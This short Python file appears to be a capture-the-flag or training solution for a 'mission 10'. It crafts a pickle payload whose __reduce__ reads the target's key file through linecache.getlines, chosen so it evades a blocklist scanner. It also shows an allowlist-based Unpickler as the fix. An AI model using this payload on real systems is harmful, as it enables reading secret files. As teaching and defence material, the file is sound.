"""One answer for mission 10."""
import io
import linecache
import pickle

from missions.common import Refused, find_flag


class Guest:
    """When this is loaded, Python calls linecache.getlines(path)."""

    def __init__(self, path):
        self.path = path

    def __reduce__(self):
        return linecache.getlines, (self.path,)


def attack(target):
    # The scanner has a list of bad names. This one is not on it.
    data = pickle.dumps(Guest(target.key_file()))
    return find_flag(target.upload(data))


class Strict(pickle.Unpickler):
    """A list of what is good. Everything else stays outside."""

    def find_class(self, module, name):
        if (module, name) != ("collections", "OrderedDict"):
            raise Refused(f"{module}.{name} is not part of a model")
        return super().find_class(module, name)


def load(data):
    return Strict(io.BytesIO(data)).load()
